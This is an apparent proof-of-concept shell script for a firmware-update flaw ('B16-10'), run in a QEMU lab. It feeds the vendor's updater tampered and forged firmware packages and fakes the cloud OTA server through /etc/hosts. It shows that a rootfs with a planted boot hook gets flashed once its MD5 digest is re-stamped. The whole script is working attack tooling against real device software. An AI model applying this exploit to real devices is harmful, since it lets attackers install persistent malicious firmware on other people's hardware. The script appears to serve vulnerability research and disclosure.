#!/bin/sh
# B16-10 PoC driver. Started by /etc/inittab (::once:/lab/poc.sh) after the firmware's
# own boot sequence (BusyBox init -> rcS -> /program/bin/init.sh) in QEMU.
# It runs the firmware's own updater (/tmp/bin/update, put there by the firmware at
# boot) on an original / tampered / forged firmware package staged in /tmp/update,
# i.e. the state the device is in after a package was downloaded and unzipped there.
export PATH=/lab/bin:/tmp/bin:/bin:/sbin:/usr/bin:/usr/sbin:/program/bin
export LD_LIBRARY_PATH=/lib:/program/lib
n=0
while [ ! -x /tmp/bin/update ] && [ "$n" -lt 45 ]; do sleep 1; n=$((n+1)); done
sleep 3
stage() {                       # $1 = VERSION variant, $2 = program.bin variant
    rm -rf /tmp/update /var/log/update.log
    mkdir -p /tmp/update
    cp /lab/pkg/VERSION.$1 /tmp/update/VERSION
    cp /lab/pkg/program.$2.bin /tmp/update/program.bin
    cp /lab/pkg/uimage.bin /tmp/update/uimage.bin
}
run() {
    echo "--- guest command: $*"
    "$@"
    echo "[exit=$?]"
    echo "--- /var/log/update.log (stderr of the flash stage):"
    cat /var/log/update.log 2>/dev/null || echo "(no update.log)"
    echo "--- /tmp/update/md5.out (digest computed by the updater):"
    cat /tmp/update/md5.out 2>/dev/null || echo "(no md5.out)"
}
echo "=== B16-10 POC BEGIN ==="
echo "### [0] emulated device"
echo "kernel: $(uname -srvm)"
echo "PID 1: $(cat /proc/1/comm)"
echo "updater under test (vendor binary, unmodified):"
ls -l /tmp/bin/update /program/bin/update_move /tmp/bin/flashwrite 2>&1
md5sum /tmp/bin/update /program/bin/update_move
echo "mtd partitions in the VM:"
cat /proc/mtd
echo ""
echo "### [A] CONTROL - original vendor package"
stage vendor vendor
echo "staged VERSION:"; grep VER_COMP /tmp/update/VERSION
echo "staged program.bin md5: $(md5sum /tmp/update/program.bin)"
run update -tftp 0.0.0.0 all -f -nf
echo ""
echo "### [B] TAMPERED program.bin (rootfs with a planted boot hook), ORIGINAL VERSION (stale digest)"
stage vendor tampered
echo "staged VERSION:"; grep VER_COMP /tmp/update/VERSION
echo "staged program.bin md5: $(md5sum /tmp/update/program.bin)"
run update -tftp 0.0.0.0 all -f -nf
echo ""
echo "### [C] FORGED package - same tampered program.bin, VERSION digest re-stamped by the attacker"
stage forged tampered
echo "staged VERSION:"; grep VER_COMP /tmp/update/VERSION
echo "staged program.bin md5: $(md5sum /tmp/update/program.bin)"
run update -tftp 0.0.0.0 all -f -nf
echo ""
echo "### [D] same forged package, only program.bin selected"
run update -tftp 0.0.0.0 program.bin -f -nf
echo ""
echo "### [F] CLOUD OTA PATH - the two steps sdk_update runs after a new-version notice"
echo "(notice faked by the attacker; the cloud name resolves to the attacker's server)"
echo "lab /etc/hosts: $(cat /etc/hosts)"
echo "eth0: $(ifconfig eth0 2>/dev/null | grep 'inet addr')"
rm -rf /tmp/update /var/log/update.log
mkdir -p /tmp/update
echo "--- guest command: /program/bin/update_http http://ezcloud.uniview.com/B16-10/update_http.zip /tmp/update/update_http.zip"
/program/bin/update_http http://ezcloud.uniview.com/B16-10/update_http.zip /tmp/update/update_http.zip
echo "[exit=$?]"
ls -l /tmp/update
echo "--- unpack step: unzip -o /tmp/update/update_http.zip -d /tmp/update/   (BusyBox unzip from the image)"
unzip -o /tmp/update/update_http.zip -d /tmp/update/
echo "--- guest command (verbatim command string in sdk_update): update -tftp 0.0.0.0 all -f -nf 1>>/var/log/update.log 2>&1"
update -tftp 0.0.0.0 all -f -nf 1>>/var/log/update.log 2>&1
echo "[exit=$?]"
echo "--- /tmp/update after the run (the zip was unpacked by the BusyBox unzip step above):"
ls -l /tmp/update
grep VER_COMP /tmp/update/VERSION
md5sum /tmp/update/program.bin
echo "--- /var/log/update.log, decisive lines:"
grep -E 'ZipFile|chkSum|checksum|flashwrite|Update (failed|success)' /var/log/update.log
echo ""
echo ""
echo "### [G] updater's own HTTP transfer mode: TAMPERED program.bin with the ORIGINAL (stale) VERSION"
echo "--- guest command: update -http http://ezcloud.uniview.com/B16-10/update_stale.zip all -f"
rm -rf /tmp/update /var/log/update.log; mkdir -p /tmp/update
update -http http://ezcloud.uniview.com/B16-10/update_stale.zip all -f 1>>/var/log/update.log 2>&1
echo "[exit=$?]"
echo "--- /tmp/update after the run:"; ls -l /tmp/update
echo "--- VERSION inside the zip the updater fetched (program.bin digest = vendor value 3f1f553f...):"
unzip -p /tmp/update/update_http.zip VERSION | grep VER_COMP
echo "--- md5 of program.bin inside that zip (the tampered image): $(unzip -p /tmp/update/update_http.zip program.bin | md5sum)"
echo "--- /var/log/update.log, decisive lines:"
grep -E 'ZipFile|chkSum|checksum|flashwrite|Start update|Update (failed|success)' /var/log/update.log
echo ""
echo "=== B16-10 POC END ==="
sleep 1
poweroff -f
